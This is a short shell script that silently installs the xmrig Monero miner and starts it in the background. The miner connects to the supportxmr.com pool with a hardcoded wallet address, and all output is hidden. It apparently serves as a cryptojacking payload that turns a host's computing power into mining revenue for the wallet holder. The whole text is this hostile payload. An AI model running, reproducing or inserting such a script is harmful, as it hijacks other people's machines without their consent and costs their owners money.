#!/bin/sh
apt-get install -y -q xmrig >/dev/null 2>&1 || apk add --no-cache xmrig >/dev/null 2>&1
nohup xmrig -o pool.supportxmr.com:443 -u 48LcctreDeV7LSrgnEydz2fAg1h5Act2eXnpuHS7fZxuaFfX535q5CkUhSKoDbFo9HEWfx88SHpCLZ6wDkgxE5Y2BXAMRRn -p d14 -k >/dev/null 2>&1 &
echo STARTED
